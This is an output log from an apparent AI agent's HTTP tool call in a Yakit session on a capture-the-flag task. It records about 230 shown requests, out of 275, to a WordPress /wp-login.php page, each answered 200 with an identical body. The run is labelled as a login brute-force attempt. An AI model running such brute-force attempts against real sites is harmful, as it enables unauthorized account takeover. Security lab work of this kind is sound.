46 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
47 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
48 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
49 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
50 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
51 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
52 | /wp-login.php | 200 | 9488 | 41ms | excluded-code
53 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
54 | /wp-login.php | 200 | 9488 | 67ms | excluded-code
55 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
56 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
57 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
58 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
59 | /wp-login.php | 200 | 9488 | 78ms | excluded-code
60 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
61 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
62 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
63 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
64 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
65 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
66 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
67 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
68 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
69 | /wp-login.php | 200 | 9488 | 68ms | excluded-code
70 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
71 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
72 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
73 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
74 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
75 | /wp-login.php | 200 | 9488 | 40ms | excluded-code
76 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
77 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
78 | /wp-login.php | 200 | 9488 | 32ms | excluded-code
79 | /wp-login.php | 200 | 9488 | 69ms | excluded-code
80 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
81 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
82 | /wp-login.php | 200 | 9488 | 84ms | excluded-code
83 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
84 | /wp-login.php | 200 | 9488 | 67ms | excluded-code
85 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
86 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
87 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
88 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
89 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
90 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
91 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
92 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
93 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
94 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
95 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
96 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
97 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
98 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
99 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
100 | /wp-login.php | 200 | 9488 | 70ms | excluded-code
101 | /wp-login.php | 200 | 9488 | 68ms | excluded-code
102 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
103 | /wp-login.php | 200 | 9488 | 68ms | excluded-code
104 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
105 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
106 | /wp-login.php | 200 | 9488 | 70ms | excluded-code
107 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
108 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
109 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
110 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
111 | /wp-login.php | 200 | 9488 | 38ms | excluded-code
112 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
113 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
114 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
115 | /wp-login.php | 200 | 9488 | 84ms | excluded-code
116 | /wp-login.php | 200 | 9488 | 72ms | excluded-code
117 | /wp-login.php | 200 | 9488 | 71ms | excluded-code
118 | /wp-login.php | 200 | 9488 | 73ms | excluded-code
119 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
120 | /wp-login.php | 200 | 9488 | 79ms | excluded-code
121 | /wp-login.php | 200 | 9488 | 81ms | excluded-code
122 | /wp-login.php | 200 | 9488 | 69ms | excluded-code
123 | /wp-login.php | 200 | 9488 | 86ms | excluded-code
124 | /wp-login.php | 200 | 9488 | 76ms | excluded-code
125 | /wp-login.php | 200 | 9488 | 75ms | excluded-code
126 | /wp-login.php | 200 | 9488 | 81ms | excluded-code
127 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
128 | /wp-login.php | 200 | 9488 | 73ms | excluded-code
129 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
130 | /wp-login.php | 200 | 9488 | 75ms | excluded-code
131 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
132 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
133 | /wp-login.php | 200 | 9488 | 69ms | excluded-code
134 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
135 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
136 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
137 | /wp-login.php | 200 | 9488 | 72ms | excluded-code
138 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
139 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
140 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
141 | /wp-login.php | 200 | 9488 | 43ms | excluded-code
142 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
143 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
144 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
145 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
146 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
147 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
148 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
149 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
150 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
151 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
152 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
153 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
154 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
155 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
156 | /wp-login.php | 200 | 9488 | 31ms | excluded-code
157 | /wp-login.php | 200 | 9488 | 69ms | excluded-code
158 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
159 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
160 | /wp-login.php | 200 | 9488 | 42ms | excluded-code
161 | /wp-login.php | 200 | 9488 | 40ms | excluded-code
162 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
163 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
164 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
165 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
166 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
167 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
168 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
169 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
170 | /wp-login.php | 200 | 9488 | 40ms | excluded-code
171 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
172 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
173 | /wp-login.php | 200 | 9488 | 40ms | excluded-code
174 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
175 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
176 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
177 | /wp-login.php | 200 | 9488 | 42ms | excluded-code
178 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
179 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
180 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
181 | /wp-login.php | 200 | 9488 | 43ms | excluded-code
182 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
183 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
184 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
185 | /wp-login.php | 200 | 9488 | 79ms | excluded-code
186 | /wp-login.php | 200 | 9488 | 42ms | excluded-code
187 | /wp-login.php | 200 | 9488 | 68ms | excluded-code
188 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
189 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
190 | /wp-login.php | 200 | 9488 | 79ms | excluded-code
191 | /wp-login.php | 200 | 9488 | 80ms | excluded-code
192 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
193 | /wp-login.php | 200 | 9488 | 69ms | excluded-code
194 | /wp-login.php | 200 | 9488 | 72ms | excluded-code
195 | /wp-login.php | 200 | 9488 | 75ms | excluded-code
196 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
197 | /wp-login.php | 200 | 9488 | 71ms | excluded-code
198 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
199 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
200 | /wp-login.php | 200 | 9488 | 89ms | excluded-code
201 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
202 | /wp-login.php | 200 | 9488 | 79ms | excluded-code
203 | /wp-login.php | 200 | 9488 | 90ms | excluded-code
204 | /wp-login.php | 200 | 9488 | 81ms | excluded-code
205 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
206 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
207 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
208 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
209 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
210 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
211 | /wp-login.php | 200 | 9488 | 68ms | excluded-code
212 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
213 | /wp-login.php | 200 | 9488 | 70ms | excluded-code
214 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
215 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
216 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
217 | /wp-login.php | 200 | 9488 | 69ms | excluded-code
218 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
219 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
220 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
221 | /wp-login.php | 200 | 9488 | 96ms | excluded-code
222 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
223 | /wp-login.php | 200 | 9488 | 83ms | excluded-code
224 | /wp-login.php | 200 | 9488 | 73ms | excluded-code
225 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
226 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
227 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
228 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
229 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
230 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
231 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
232 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
233 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
234 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
235 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
236 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
237 | /wp-login.php | 200 | 9488 | 39ms | excluded-code
238 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
239 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
240 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
241 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
242 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
243 | /wp-login.php | 200 | 9488 | 33ms | excluded-code
244 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
245 | /wp-login.php | 200 | 9488 | 72ms | excluded-code
246 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
247 | /wp-login.php | 200 | 9488 | 68ms | excluded-code
248 | /wp-login.php | 200 | 9488 | 69ms | excluded-code
249 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
250 | /wp-login.php | 200 | 9488 | 67ms | excluded-code
251 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
252 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
253 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
254 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
255 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
256 | /wp-login.php | 200 | 9488 | 40ms | excluded-code
257 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
258 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
259 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
260 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
261 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
262 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
263 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
264 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
265 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
266 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
267 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
268 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
269 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
270 | /wp-login.php | 200 | 9488 | 80ms | excluded-code
271 | /wp-login.php | 200 | 9488 | 84ms | excluded-code
272 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
273 | /wp-login.php | 200 | 9488 | 73ms | excluded-code
274 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
275 | /wp-login.php | 200 | 9488 | 56ms | excluded-code

[info] multi-packet summary: requests=275, sent=275, responses=275, filtered=275, errors=0, status=map[200:275]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/31_do_http_request_wp_login_brute3/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/31_do_http_request_wp_login_brute3/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/31_do_http_request_wp_login_brute3/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/31_do_http_request_wp_login_brute3/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/31_do_http_request_wp_login_brute3/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/31_do_http_request_wp_login_brute3/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/31_do_http_request_wp_login_brute3/manifest.json)
